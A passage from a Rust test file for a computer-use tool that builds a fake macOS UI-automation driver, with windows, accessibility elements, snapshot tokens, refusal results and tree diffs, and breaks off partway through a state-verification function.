//! port-of: main/services/computer-use/computer-use-tool.test.ts

use std::collections::{BTreeMap, BTreeSet};
use std::future::Future;
use std::pin::Pin;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use aiden_json::{Object, Value, json};
use async_trait::async_trait;
use tokio::sync::Notify;
use tokio_util::sync::CancellationToken;

use aiden_computer_use::access_gate::COMPUTER_USE_SETUP_REASON;
use aiden_computer_use::contract::{CuaDriverError, CuaDriverToolInfo};
use aiden_computer_use::controller::{
    COMPUTER_USE_DISCOVERY_TIMEOUT_MS, ComputerUseApprovalElement, ComputerUseController, ComputerUseToolResult,
    ControllerLifecycleState, ToolContentBlock, authorize_allowed_computer_use_action,
};
use aiden_computer_use::driver::{CuaDriverCallOptions, CuaDriverHostFactory, CuaDriverHostLike, CuaDriverSessionLike};
use aiden_computer_use::fake_driver::pinned_tool_catalog;
use aiden_computer_use::safety::normalize_computer_use_args;
use aiden_computer_use::tool::{
    BOT_COMPUTER_USE_REVOKED_REASON, BotClassifiableComputerUseAction, BotComputerUseAccess, bot_computer_use_approval,
    computer_use_system_prompt_section, computer_use_tool_descriptor, computer_use_tool_parameters_schema,
    validate_computer_use_tool_arguments,
};

/// `SCREENSHOT_SENTINEL`: the PNG header the fake driver returns for Safari's 200x100 window at 2x.
fn screenshot_sentinel() -> String {
    png_header_base64(400, 200)
}

#[derive(Clone)]
struct RecordedCall {
    name: String,
    args: Object,
    timeout: Option<Duration>,
}

type AsyncCallHandler = Arc<
    dyn Fn(String, Object, CuaDriverCallOptions) -> Pin<Box<dyn Future<Output = Result<Value, CuaDriverError>> + Send>>
        + Send
        + Sync,
>;

/// Faithful port of `FakeCuaDriver` (`fixtures/cua-driver-catalog.mjs`): closed argument
/// schemas, per-window snapshot tokens the next capture stales, same-session screenshot
/// context for pixels, lean `get_window_state` (structured `elements` only for
/// `tree_format` elements/both or `full_output`), markdown `since` diffs, and the closed
/// ActionResult on success.
struct DriverModel {
    windows: Vec<Value>,
    apps: Vec<Value>,
    elements_fn: Arc<dyn Fn(&Value) -> Vec<Value> + Send + Sync>,
    screenshot_scale: f64,
    host_bundle_id: String,
    permissions: (bool, bool),
    action_overrides: BTreeMap<String, Arc<dyn Fn(&Object) -> Value + Send + Sync>>,
    /// `TOOL_DEFINITIONS` schemas (the driver's own copy; a session catalog edit never reaches it).
    catalog: BTreeMap<String, CuaDriverToolInfo>,
    snapshots: FakeSnapshotStore,
}

#[derive(Default)]
struct FakeSnapshotStore {
    next_id: u64,
    /// `"pid:windowId"` -> (snapshot id, with screenshot)
    windows: BTreeMap<String, (u64, bool)>,
    /// snapshot_id -> (pid, windowId, view key, markdown)
    baselines: BTreeMap<String, (String, String, Value, String)>,
}

fn snapshot_name(id: u64) -> String {
    format!("s{id:08x}")
}

/// JS template-literal rendering of an optional JSON value (`${value}`).
fn js_str(value: Option<&Value>) -> String {
    match value {
        None => "undefined".to_owned(),
        Some(Value::String(s)) => s.to_string(),
        Some(v) => match v.as_f64() {
            Some(n) if n.fract() == 0.0 && n.abs() < 1e15 => format!("{}", n as i64),
            Some(n) => format!("{n}"),
            None => aiden_json::to_string(v),
        },
    }
}

/// `Math.round`.
fn js_round(n: f64) -> f64 {
    (n + 0.5).floor()
}

fn num(value: Option<&Value>) -> Option<f64> {
    value.and_then(Value::as_f64)
}

fn obj_get<'a>(value: &'a Value, key: &str) -> Option<&'a Value> {
    value.as_object().and_then(|o| o.get(key))
}

/// `pngHeaderBase64`: a PNG signature and IHDR size prefix the controller can size without decoding.
fn png_header_base64(width: u32, height: u32) -> String {
    use base64::Engine as _;
    let mut header = vec![137u8, 80, 78, 71, 13, 10, 26, 10, 0, 0, 0, 0, 0, 0, 0, 0];
    header.extend_from_slice(&width.to_be_bytes());
    header.extend_from_slice(&height.to_be_bytes());
    base64::engine::general_purpose::STANDARD.encode(header)
}

fn default_windows() -> Vec<Value> {
    vec![
        json!({ "pid": 42, "window_id": 7, "app_name": "Safari", "title": "Example", "bounds": { "x": 100, "y": 50, "width": 200, "height": 100 }, "layer": 0, "z_index": 9, "is_on_screen": true }),
        json!({ "pid": 84, "window_id": 8, "app_name": "Hidden App", "title": "Background", "bounds": { "x": 0, "y": 0, "width": 300, "height": 200 }, "layer": 0, "z_index": 1, "is_on_screen": false }),
        json!({ "pid": 99, "window_id": 9, "app_name": "Finder", "title": "Desktop", "bounds": { "x": 0, "y": 0, "width": 1440, "height": 900 }, "layer": 0, "z_index": 0, "is_on_screen": true }),
    ]
}

fn default_apps() -> Vec<Value> {
    vec![
        json!({ "pid": 42, "name": "Safari", "bundle_id": "com.apple.Safari", "running": true, "active": true }),
        json!({ "pid": 84, "name": "Hidden App", "bundle_id": "com.example.hidden", "running": true, "active": false }),
        json!({ "pid": 99, "name": "Finder", "bundle_id": "com.apple.finder", "running": true, "active": false }),
    ]
}

fn default_elements() -> Vec<Value> {
    vec![
        json!({ "role": "AXButton", "label": "First", "frame": { "x": 110, "y": 60, "w": 20, "h": 20 }, "depth": 1 }),
        json!({ "role": "AXButton", "label": "Second", "frame": { "x": 250, "y": 100, "w": 20, "h": 20 }, "depth": 1 }),
    ]
}

/// `ECHO_ROW_ELEMENTS`: a dialog whose static-text leaf echoes its parent's title.
fn echo_row_elements() -> Vec<Value> {
    vec![
        json!({ "role": "AXGroup", "label": "Discard changes?", "frame": { "x": 110, "y": 50, "w": 200, "h": 80 }, "depth": 1 }),
        json!({ "role": "AXStaticText", "label": "Discard changes?", "echo": true, "frame": { "x": 120, "y": 55, "w": 120, "h": 16 }, "depth": 2 }),
        json!({ "role": "AXButton", "label": "Cancel", "frame": { "x": 130, "y": 100, "w": 60, "h": 20 }, "depth": 2 }),
        json!({ "role": "AXButton", "label": "Delete", "frame": { "x": 220, "y": 100, "w": 60, "h": 20 }, "depth": 2 }),
    ]
}

/// `ECHO_ROW_PRUNED_ELEMENTS`.
fn echo_row_pruned_elements() -> Vec<Value> {
    echo_row_elements().into_iter().filter(|row| obj_get(row, "echo") != Some(&Value::Bool(true))).collect()
}

/// Required arguments of the pinned `TOOL_DEFINITIONS` closed schemas.
fn ts_required_arguments(name: &str) -> &'static [&'static str] {
    match name {
        "get_window_state" => &["pid", "window_id"],
        "verify_state" => &["pid", "window_id", "expect"],
        "bring_to_front" => &["pid"],
        "drag" => &["from_x", "from_y", "to_x", "to_y"],
        "scroll" => &["direction"],
        "type_text" => &["text"],
        "press_key" => &["key"],
        "hotkey" => &["keys"],
        "set_value" => &["value"],
        "invoke_menu" => &["pid", "window_id", "path"],
        "set_window_frame" => &["pid", "window_id", "x", "y", "width", "height"],
        _ => &[],
    }
}

/// `^s[0-9a-f]{8}:[0-9]+$`
fn element_token_matches_schema(token: &str) -> bool {
    let Some((snap, index)) = token.split_once(':') else { return false };
    snap.len() == 9
        && snap.starts_with('s')
        && snap[1..].chars().all(|c| c.is_ascii_digit() || ('a'..='f').contains(&c))
        && !index.is_empty()
        && index.chars().all(|c| c.is_ascii_digit())
}

fn is_safe_integer(value: Option<&Value>) -> bool {
    num(value).is_some_and(|n| n.fract() == 0.0 && n.abs() <= 9_007_199_254_740_991.0)
}

/// TS `refusalResult`: `{status:"refused", refusal:{code,message}, ...extra}`.
fn refusal_result(code: &str, message: &str, extra: Value) -> Value {
    let mut sc = Object::new();
    sc.insert("status", Value::from("refused"));
    sc.insert("refusal", json!({ "code": code, "message": message }));
    if let Some(extra) = extra.as_object() {
        for (k, v) in extra.iter() {
            sc.insert(k.as_str(), v.clone());
        }
    }
    json!({ "isError": true, "content": [{ "type": "text", "text": message }], "structuredContent": Value::Object(sc) })
}

/// TS `codedRefusal`: a window-target refusal `{code, effect:"refused", ...extra}`.
fn coded_refusal(code: &str, message: &str, extra: Value) -> Value {
    let mut sc = Object::new();
    sc.insert("code", Value::from(code));
    sc.insert("effect", Value::from("refused"));
    if let Some(extra) = extra.as_object() {
        for (k, v) in extra.iter() {
            sc.insert(k.as_str(), v.clone());
        }
    }
    json!({ "isError": true, "content": [{ "type": "text", "text": message }], "structuredContent": Value::Object(sc) })
}

/// TS `backgroundUnavailable`.
fn background_unavailable(message: &str, escalation_reason: &str, fields: Value) -> Value {
    let mut sc = fields.as_object().cloned().unwrap_or_default();
    sc.insert("code", Value::from("background_unavailable"));
    sc.insert("suggestion", Value::from("Retry this action with delivery_mode:\"foreground\"."));
    sc.insert("escalation", json!({ "recommended": "foreground", "reason": escalation_reason }));
    json!({ "isError": true, "content": [{ "type": "text", "text": message }], "structuredContent": Value::Object(sc) })
}

/// TS `dragAndDropSessionRefusal`.
fn drag_and_drop_session_refusal(pid: u64, window_id: u64) -> Value {
    background_unavailable(
        &format!(
            "The background drag in pid {pid} window {window_id} started a macOS drag-and-drop session (for example reordering a list, moving a file or dragging page content). macOS tracks drag-and-drop with the real pointer, so the drop did not land at the requested point; the driver released at once. Look for a route that is not a drag (a Move Up/Down button or menu item, a context-menu command, a keyboard shortcut, cut and paste). If the drag is the only route and the user allows the window to come forward, retry with delivery_mode:\"foreground\"."
        ),
        "drag-and-drop sessions follow the hardware pointer on macOS",
        json!({
            "effect": "no_drop",
            "event_kind": "mouse_drag",
            "reason": "drag_and_drop_session",
            "requires": ["delivery_mode:foreground", "window_id"]
        }),
    )
}

/// TS `windowServerConnectionRefusal`.
fn window_server_connection_refusal(pid: u64, window_id: u64) -> Value {
    background_unavailable(
        &format!(
            "Background input is not available for pid {pid}: the WindowServer connection is invalid (SLPSPostEventRecordTo returned 1002)."
        ),
        "the daemon has no valid WindowServer connection, so no-raise focus cannot work; run the app-bundle daemon, or retry with delivery_mode:\"foreground\".",
        json!({
            "reason": "windowserver_connection_invalid",
            "status": 1002,
            "effect": "refused",
            "pid": pid,
            "window_id": window_id
        }),
    )
}

/// TS `actionResult`: successful closed ActionResult.
fn action_result(name: &str, overrides: Value) -> Value {
    let summary = obj_get(&overrides, "summary")
        .and_then(Value::as_str)
        .map_or_else(|| format!("{name} delivered"), ToOwned::to_owned);
    let mut sc = Object::new();
    sc.insert("effect", Value::from("unverifiable"));
    sc.insert("route", Value::from("accessibility"));
    sc.insert("delivery", json!({ "mode": "background" }));
    if let Some(o) = overrides.as_object() {
        for (k, v) in o.iter() {
            sc.insert(k.as_str(), v.clone());
        }
    }
    sc.insert("summary", Value::from(summary.as_str()));
    json!({ "content": [{ "type": "text", "text": summary }], "structuredContent": Value::Object(sc) })
}

/// Flat `{pid, window_id}` for an action call, from `target` or legacy fields (`actionWindow`).
fn action_window(args: &Object) -> (Option<Value>, Option<Value>) {
    if let Some(target) = args.get("target") {
        return (obj_get(target, "pid").cloned(), obj_get(target, "window_id").cloned());
    }
    (args.get("pid").cloned(), args.get("window_id").cloned())
}

/// The row-level `diffRows` stand-in for `window_state_view.rs::diff_markdown`.
struct RowDiff {
    empty: bool,
    text: String,
    counts: (usize, usize, usize),
    kept: Vec<u64>,
}

fn diff_rows(old_markdown: &str, new_markdown: &str, since: &str, snapshot_id: &str) -> RowDiff {
    struct Row {
        text: String,
        key: String,
        index: Option<u64>,
    }
    let parse = |markdown: &str| -> Vec<Row> {
        markdown
            .split('\n')
            .filter(|line| line.trim().starts_with("- "))
            .map(|line| {
                let text = line.trim()[2..].to_owned();
                let parsed = text.strip_prefix('[').and_then(|rest| {
                    let close = rest.find(']')?;
                    let digits = &rest[..close];
                    if digits.is_empty() || !digits.chars().all(|c| c.is_ascii_digit()) {
                        return None;
                    }
                    let after = rest[close + 1..].trim_start();
                    Some((digits.parse::<u64>().ok()?, after.to_owned()))
                });
                match parsed {
                    Some((index, key)) => Row { text, key, index: Some(index) },
                    None => Row { key: text.clone(), text, index: None },
                }
            })
            .collect()
    };
    let old_rows = parse(old_markdown);
    let new_rows = parse(new_markdown);
    let old_keys: BTreeSet<&str> = old_rows.iter().map(|r| r.key.as_str()).collect();
    let new_keys: BTreeSet<&str> = new_rows.iter().map(|r| r.key.as_str()).collect();
    let mut added: Vec<&Row> = Vec::new();
    let mut changed: Vec<&Row> = Vec::new();
    let mut replaced: BTreeSet<&str> = BTreeSet::new();
    for row in &new_rows {
        if old_keys.contains(row.key.as_str()) {
            continue;
        }
        let old = old_rows.iter().find(|c| c.index == row.index && !new_keys.contains(c.key.as_str()));
        if let Some(old) = old {
            replaced.insert(old.key.as_str());
            changed.push(row);
        } else {
            added.push(row);
        }
    }
    let removed: Vec<&Row> =
        old_rows.iter().filter(|r| !new_keys.contains(r.key.as_str()) && !replaced.contains(r.key.as_str())).collect();
    let counts = (added.len(), changed.len(), removed.len());
    let empty = added.is_empty() && changed.is_empty() && removed.is_empty();
    let text = if empty {
        format!(
            "no change since {since}. Rows and indices are as before; use snapshot_id {snapshot_id} in element_tokens ({snapshot_id}:N)."
        )
    } else {
        let mut lines = vec![format!(
            "since {since}: {} added, {} changed, {} removed. Use element_tokens {snapshot_id}:N for + and ~ rows and unchanged rows; - ids are from {since}.",
            counts.0, counts.1, counts.2
        )];
        lines.extend(added.iter().map(|r| format!("+ {}", r.text)));
        lines.extend(changed.iter().map(|r| format!("~ {}", r.text)));
        lines.extend(removed.iter().map(|r| format!("- {}", r.text)));
        lines.join("\n")
    };
    let kept = added.iter().chain(changed.iter()).filter_map(|r| r.index).collect();
    RowDiff { empty, text, counts, kept }
}

impl FakeSnapshotStore {
    fn publish(&mut self, pid: &str, window_id: &str, with_screenshot: bool) -> (u64, Vec<String>) {
        let key = format!("{pid}:{window_id}");
        self.next_id += 1;
        let id = self.next_id;
        let previous = self.windows.insert(key, (id, with_screenshot));
        (id, previous.map(|(prev, _)| vec![snapshot_name(prev)]).unwrap_or_default())
    }

    /// Returns a refusal result, or `None` when the call may proceed (`admit`).
    fn admit(&self, name: &str, args: &Object) -> Option<Value> {
        let (pid, window_id) = action_window(args);
        let pid_s = js_str(pid.as_ref());
        let wid_s = js_str(window_id.as_ref());
        if let Some(token) = args.get("element_token").and_then(Value::as_str) {
            let snapshot = token.split(':').next().unwrap_or("");
            let prefix = format!("{pid_s}:");
            let live =
                self.windows.iter().any(|(key, (id, _))| key.starts_with(&prefix) && snapshot_name(*id) == snapshot);
            if !live {
                return Some(refusal_result(
                    "stale_element_token",
                    &format!(
                        "element_token is stale; call get_window_state again to refresh; pid {pid_s} has no current snapshot"
                    ),
                    json!({ "current_snapshots": [] }),
                ));
            }
            return None;
        }
        let pixels = name != "set_window_frame" && ["x", "from_x"].iter().any(|k| num(args.get(k)).is_some());
        if pixels {
            let snapshot = self.windows.get(&format!("{pid_s}:{wid_s}"));
            if !snapshot.is_some_and(|(_, shot)| *shot) {
                let mut sc = Object::new();
                sc.insert("code", Value::from("screenshot_context_missing"));
                if let Some(p) = pid {
                    sc.insert("pid", p);
                }
                if let Some(w) = window_id {
                    sc.insert("window_id", w);
                }
                return Some(json!({
                    "isError": true,
                    "content": [{ "type": "text", "text": "No current snapshot for this window contains a screenshot owned by this session. Call get_window_state with a screenshot on the same connection before using pixels." }],
                    "structuredContent": Value::Object(sc)
                }));
            }
        }
        if name == "click"
            && args.get("modifier").and_then(Value::as_array).is_some_and(|m| !m.is_empty())
            && (args.get("delivery_mode").and_then(Value::as_str) != Some("foreground") || window_id.is_none())
        {
            return Some(json!({
                "isError": true,
                "content": [{ "type": "text", "text": "click modifiers require delivery_mode:\"foreground\" and window_id on macOS" }],
                "structuredContent": { "code": "tool_invocation_failed" }
            }));
        }
        None
    }
}

impl DriverModel {
    fn new() -> Self {
        Self {
            windows: default_windows(),
            apps: default_apps(),
            elements_fn: Arc::new(|_| default_elements()),
            screenshot_scale: 2.0,
            host_bundle_id: "com.sambitcreate.aiden-agent.cua-driver".to_owned(),
            permissions: (true, true),
            action_overrides: BTreeMap::new(),
            catalog: pinned_tool_catalog(),
            snapshots: FakeSnapshotStore::default(),
        }
    }

    /// TS `fakeResponse`: the 0.36.0 driver's answer, with extra driver data Aiden must not forward.
    fn call(&mut self, name: &str, args: &Object) -> Value {
        let mut result = self.driver_call(name, args);
        if matches!(name, "list_windows" | "get_window_state")
            && let Some(o) = result.as_object_mut()
        {
            let mut sc = o.get("structuredContent").and_then(Value::as_object).cloned().unwrap_or_default();
            sc.insert("raw_secret", Value::from("SHOULD_NOT_LEAK"));
            o.insert("structuredContent", Value::Object(sc));
        }
        result
    }

    /// TS `FakeCuaDriver.call`.
    fn driver_call(&mut self, name: &str, args: &Object) -> Value {
        if matches!(name, "run_steps" | "run_actions" | "run_script") {
            return refusal_result("tool_not_allowed", &format!("{name} is not allowed"), json!({}));
        }
        if let Some(refused) = self.argument_refusal(name, args) {
            return refused;
        }
        match name {
            "start_session" | "end_session" => json!({
                "content": [{ "type": "text", "text": format!("{name} ok") }],
                "structuredContent": {
                    "session": args.get("session").cloned().unwrap_or_else(|| Value::from("")),
                    "active": name == "start_session"
                }
            }),
            "health_report" => {
                let include: Option<BTreeSet<String>> = args
                    .get("include")
                    .and_then(Value::as_array)
                    .map(|a| a.iter().filter_map(Value::as_str).map(ToOwned::to_owned).collect());
                let checks: Vec<Value> = ["binary_version", "platform_supported", "session_active"]
                    .iter()
                    .map(|check| match &include {
                        Some(set) if !set.contains(*check) => {
                            json!({ "name": check, "status": "skip", "message": "Skipped by include/skip filter." })
                        }
                        _ => json!({ "name": check, "status": "pass", "message": format!("{check} ok") }),
                    })
                    .collect();
                json!({
                    "content": [{ "type": "text", "text": "cua-driver 0.36.0 on darwin — ok" }],
                    "structuredContent": { "schema_version": "1", "platform": "darwin", "driver_version": "0.36.0", "overall": "ok", "checks": checks }
                })
            }
            "check_permissions" => json!({
                "content": [{ "type": "text", "text": "Permission status." }],
                "structuredContent": {
                    "accessibility": self.permissions.0,
                    "screen_recording": self.permissions.1,
                    "screen_recording_capturable": null,
                    "direct_capture_status": "not_checked",
                    "direct_capture_error": null,
                    "source": {
                        "attribution": "host",
                        "host_bundle_id": self.host_bundle_id.as_str(),
                        "embedded": true,
                        "direct_runtime": false,
                        "pid": 4242,
                        "responsible_ppid": 4241,
                        "executable": "/Applications/Aiden Agent.app/Contents/Helpers/cua-driver",
                        "disclaim_env": false,
                        "note": "Embedded mode."
                    }
                }
            }),
            "list_apps" => json!({
                "content": [{ "type": "text", "text": format!("Found {} apps.", self.apps.len()) }],
                "structuredContent": { "apps": self.apps.clone() }
            }),
            "list_windows" => {
                let windows: Vec<Value> = self
                    .windows
                    .iter()
                    .filter(|w| {
                        (args.get("pid").is_none() || obj_get(w, "pid") == args.get("pid"))
                            && args.get("app").is_none_or(|app| self.app_filter_matches(app, w))
                            && (args.get("on_screen_only") != Some(&Value::Bool(true))
                                || obj_get(w, "is_on_screen") == Some(&Value::Bool(true)))
                    })
                    .cloned()
                    .collect();
                json!({
                    "content": [{ "type": "text", "text": format!("Found {} windows.", windows.len()) }],
                    "structuredContent": { "windows": windows, "current_space_id": 1 }
                })
            }
            "get_window_state" => self.window_state(args),
            "verify_state" => self.verify_state(args),
            "bring_to_front" => json!({
                "content": [{ "type": "text", "text": "Brought window to front." }],
                "structuredContent": {
                    "status": "ok",
                    "code": "bring_to_front_exact_window_verified",
                    "pid": args.get("pid").cloned().unwrap_or(Value::Null),
                    "window_id": args.get("window_id").cloned().unwrap_or(Value::Null),
                    "activated": true
                }
            }),
            _ => self.action(name, args),
        }
    }

    /// `tool_args.rs::app_filter_matches`: name substring or exact bundle id, ignoring case.
    fn app_filter_matches(&self, filter: &Value, window: &Value) -> bool {
        let query = js_str(Some(filter)).trim().to_lowercase();
        if query.is_empty() {
            return true;
        }
        let bundle = self
            .apps
            .iter()
            .find(|app| obj_get(app, "pid") == obj_get(window, "pid"))
            .and_then(|app| obj_get(app, "bundle_id"))
            .and_then(Value::as_str);
        if bundle.is_some_and(|b| b.to_lowercase() == query) {
            return true;
        }
        obj_get(window, "app_name").and_then(Value::as_str).unwrap_or("").to_lowercase().contains(&query)
    }

    /// The dispatch-boundary check (`argumentRefusal`).
    fn argument_refusal(&self, name: &str, args: &Object) -> Option<Value> {
        let Some(tool) = self.catalog.get(name) else {
            return Some(refusal_result("unknown_tool", &format!("Unknown tool: {name}"), json!({})));
        };
        let schema = tool.input_schema.clone().unwrap_or(Value::Null);
        let properties = obj_get(&schema, "properties").and_then(Value::as_object).cloned().unwrap_or_default();
        if obj_get(&schema, "additionalProperties") == Some(&Value::Bool(false))
            && let Some((unknown, _)) = args.iter().find(|(k, _)| !properties.contains_key(k.as_str()))
        {
            return Some(refusal_result(
                "invalid_arguments",
                &format!("{name}: unknown argument {unknown}"),
                json!({}),
            ));
        }
        if let Some(missing) = ts_required_arguments(name).iter().find(|k| !args.contains_key(k)) {
            return Some(refusal_result(
                "invalid_arguments",
                &format!("{name}: missing required {missing}"),
                json!({}),
            ));
        }
        if let Some(target) = args.get("target") {
            if args.contains_key("pid") || args.contains_key("window_id") || args.contains_key("scope") {
                return Some(coded_refusal(
                    "invalid_action_target",
                    "target cannot be combined with legacy scope, pid, or window_id fields",
                    json!({}),
                ));
            }
            let ok = obj_get(target, "kind").and_then(Value::as_str) == Some("window")
                && is_safe_integer(obj_get(target, "pid"))
                && is_safe_integer(obj_get(target, "window_id"))
                && target.as_object().is_some_and(|o| o.len() == 3);
            if !ok {
                return Some(coded_refusal(
                    "invalid_action_target",
                    "window target accepts only kind, pid, and window_id",
                    json!({}),
                ));
            }
        }
        if let Some(token) = args.get("element_token")
            && !element_token_matches_schema(&js_str(Some(token)))
        {
            return Some(refusal_result(
                "invalid_arguments",
                &format!("{name}: element_token does not match the schema"),
                json!({}),
            ));
        }
        None
    }

    fn window_state(&mut self, args: &Object) -> Value {
        let Some(window) = self.windows.iter().find(|w| obj_get(w, "window_id") == args.get("window_id")).cloned()
        else {
            return coded_refusal(
                "window_id_not_found",
                &format!("window_id {} was not found", js_str(args.get("window_id"))),
                json!({}),
            );
        };
        let w_pid = obj_get(&window, "pid").cloned().unwrap_or(Value::Null);
        let w_id = obj_get(&window, "window_id").cloned().unwrap_or(Value::Null);
        if Some(&w_pid) != args.get("pid") {
            return coded_refusal(
                "window_owner_pid_mismatch",
                &format!(
                    "window_id {} is owned by pid {}, not {}",
                    js_str(args.get("window_id")),
                    js_str(Some(&w_pid)),
                    js_str(args.get("pid"))
                ),
                json!({}),
            );
        }
        let with_tree = args.get("include_accessibility_tree") != Some(&Value::Bool(false));
        let with_screenshot = args.get("include_screenshot") != Some(&Value::Bool(false));
        if !with_tree && !with_screenshot {
            return json!({
                "isError": true,
                "content": [{ "type": "text", "text": "include_accessibility_tree:false and include_screenshot:false leave nothing to return" }],
                "structuredContent": { "code": "invalid_arguments" }
            });
        }
        let pid_s = js_str(Some(&w_pid));
        let wid_s = js_str(Some(&w_id));
        let (id, invalidated) = self.snapshots.publish(&pid_s, &wid_s, with_screenshot);
        let bounds = obj_get(&window, "bounds").cloned().unwrap_or(Value::Null);
        let bx = num(obj_get(&bounds, "x")).unwrap_or(0.0);
        let by = num(obj_get(&bounds, "y")).unwrap_or(0.0);
        let width = js_round(num(obj_get(&bounds, "width")).unwrap_or(0.0) * self.screenshot_scale);
        let height = js_round(num(obj_get(&bounds, "height")).unwrap_or(0.0) * self.screenshot_scale);
        let rows: Vec<Value> = if with_tree {
            let limit = num(args.get("max_elements")).unwrap_or(2_000.0) as usize;
            (self.elements_fn)(&window).into_iter().take(limit).collect()
        } else {
            Vec::new()
        };
        let scale = self.screenshot_scale;
        let elements: Vec<Value> = rows
            .into_iter()
            .enumerate()
            .map(|(index, row)| {
                let mut o = row.as_object().cloned().unwrap_or_default();
                o.insert("element_index", Value::from(index as f64));
                o.insert("element_token", Value::from(format!("{}:{index}", snapshot_name(id))));
                if with_screenshot && let Some(frame) = row.as_object().and_then(|r| r.get("frame")).cloned() {
                    o.insert(
                        "screenshot_frame",
                        json!({
                            "x": js_round((num(obj_get(&frame, "x")).unwrap_or(0.0) - bx) * scale),
                            "y": js_round((num(obj_get(&frame, "y")).unwrap_or(0.0) - by) * scale),
                            "w": js_round(num(obj_get(&frame, "w")).unwrap_or(0.0) * scale),
                            "h": js_round(num(obj_get(&frame, "h")).unwrap_or(0.0) * scale),
                        }),
                    );
                }
                Value::Object(o)
            })
            .collect();
        let mut content = Vec::new();
        if with_screenshot {
            content.push(json!({ "type": "image", "data": png_header_base64(width as u32, height as u32), "mimeType": "image/png" }));
        }
        content.push(
            json!({ "type": "text", "text": format!("window_id={wid_s} pid={pid_s} elements={}", elements.len()) }),
        );
        let with_elements = matches!(args.get("tree_format").and_then(Value::as_str), Some("elements" | "both"))
            || args.get("full_output") == Some(&Value::Bool(true));
        let tree_markdown = elements
            .iter()
            .filter(|row| obj_get(row, "echo") != Some(&Value::Bool(true)))
            .map(|row| {
                let depth = num(obj_get(row, "depth")).unwrap_or(0.0) as usize;
                let value =
                    obj_get(row, "value").map(|v| format!(" = {}", aiden_json::to_string(v))).unwrap_or_default();
                format!(
                    "{}- [{}] {} {}{}",
                    "  ".repeat(depth),
                    js_str(obj_get(row, "element_index")),
                    obj_get(row, "role").map_or_else(|| "undefined".to_owned(), |r| js_str(Some(r))),
                    obj_get(row, "label").and_then(Value::as_str).unwrap_or(""),
                    value
                )
                .trim_end()
                .to_owned()
            })
            .collect::<Vec<_>>()
            .join("\n");
        let snapshot_id = snapshot_name(id);
        // `sinceView`: a diff against a remembered read of the same window and view, or a fallback.
        enum Since {
            Fallback(&'static str),
            Diff(RowDiff),
        }
        let view_key = args.get("max_elements").cloned().unwrap_or(Value::Null);
        let since = match args.get("since").and_then(Value::as_str) {
            Some(since) if with_tree && args.get("full_output") != Some(&Value::Bool(true)) => {
                Some(match self.snapshots.baselines.get(since) {
                    None => Since::Fallback("unknown_snapshot"),
                    Some((old_pid, old_wid, _, _)) if *old_pid != pid_s || *old_wid != wid_s => {
                        Since::Fallback("other_window")
                    }
                    Some((_, _, old_view, _)) if *old_view != view_key => Since::Fallback("view_changed"),
                    Some((_, _, _, old_markdown)) => {
                        Since::Diff(diff_rows(old_markdown, &tree_markdown, since, &snapshot_id))
                    }
                })
            }
            _ => None,
        };
        if with_tree {
            self.snapshots
                .baselines
                .insert(snapshot_id.clone(), (pid_s.clone(), wid_s.clone(), view_key, tree_markdown.clone()));
        }
        let mut sc = Object::new();
        sc.insert("window_id", w_id.clone());
        sc.insert("pid", w_pid.clone());
        sc.insert("element_count", Value::from(elements.len() as f64));
        if let Some(Since::Diff(diff)) = &since {
            let focused = if diff.empty {
                elements.iter().find(|row| obj_get(row, "focused") == Some(&Value::Bool(true)))
            } else {
                None
            };
            let last = content.len() - 1;
            content[last] = json!({
                "type": "text",
                "text": format!("window_id={wid_s} pid={pid_s} snapshot_id={snapshot_id}\n{}", diff.text)
            });
            if with_elements {
                let kept: Vec<Value> = elements
                    .iter()
                    .filter(|row| num(obj_get(row, "element_index")).is_some_and(|i| diff.kept.contains(&(i as u64))))
                    .cloned()
                    .collect();
                sc.insert("elements", Value::Array(kept));
            }
            sc.insert("snapshot_id", Value::from(snapshot_id.as_str()));
            if !invalidated.is_empty() {
                sc.insert("invalidated_snapshot_ids", json!(invalidated));
            }
            sc.insert("since", args.get("since").cloned().unwrap_or(Value::Null));
            sc.insert("since_status", Value::from(if diff.empty { "no_change" } else { "diff" }));
            sc.insert("tree_diff", Value::from(diff.text.as_str()));
            sc.insert(
                "diff_counts",
                json!({ "added": diff.counts.0 as f64, "changed": diff.counts.1 as f64, "removed": diff.counts.2 as f64 }),
            );
            if let Some(focused) = focused {
                let label = obj_get(focused, "label").and_then(Value::as_str).filter(|l| !l.is_empty());
                sc.insert(
                    "focused_element",
                    Value::from(format!(
                        "[{}] {}{}",
                        js_str(obj_get(focused, "element_index")),
                        js_str(obj_get(focused, "role")),
                        label.map(|l| format!(" \"{l}\"")).unwrap_or_default()
                    )),
                );
            }
            sc.insert("app_name", obj_get(&window, "app_name").cloned().unwrap_or(Value::Null));
            sc.insert("window_title", obj_get(&window, "title").cloned().unwrap_or(Value::Null));
            return json!({ "content": content, "structuredContent": Value::Object(sc) });
        }
        sc.insert("total_element_count", Value::from(elements.len() as f64));
        sc.insert("returned_element_count", Value::from(elements.len() as f64));
        sc.insert("elements_complete", Value::Bool(false));
        sc.insert("tree_markdown", Value::from(tree_markdown.as_str()));
        if with_elements {
            sc.insert("elements", Value::Array(elements));
        }
        if let Some(Since::Fallback(reason)) = since {
            sc.insert("since", args.get("since").cloned().unwrap_or(Value::Null));
            sc.insert("since_status", Value::from(reason));
        }
        sc.insert("snapshot_id", Value::from(snapshot_id.as_str()));
        if !invalidated.is_empty() {
            sc.insert("invalidated_snapshot_ids", json!(invalidated));
        }
        if with_screenshot {
            sc.insert("screenshot_width", Value::from(width));
            sc.insert("screenshot_height", Value::from(height));
            sc.insert("screenshot_mime_type", Value::from("image/png"));
            sc.insert("window_bounds", bounds);
            sc.insert("screenshot_scale", Value::from(self.screenshot_scale));
            sc.insert("screenshot_frame_valid", Value::Bool(true));
        }
        sc.insert("app_name", obj_get(&window, "app_name").cloned().unwrap_or(Value::Null));
        sc.insert("window_title", obj_get(&window, "title").cloned().unwrap_or(Value::Null));
        json!({ "content": content, "structuredContent": Value::Object(sc) })
    }

    /// `expectation.rs`: one sample, AND of predicates, absence never provable (`verifyState`).
    fn verify_state(&self, args: &Object) -> Value {
        let window = self
            .windows
            .iter()
            .find(|w| obj_get(w, "pid") == args.get("pid") && obj_get(w, "window_id") == args.get("window_id"))
            .cloned();
        let expect = args.get("expect").and_then(Value::as_array).cloned().unwrap_or_default();
        for (index, predicate) in expect.iter().enumerate() {
            if obj_get(predicate, "element").and_then(|e| obj_get(e, "exists")) == Some(&Value::Bool(false)) {
                return json!({
                    "isError": true,
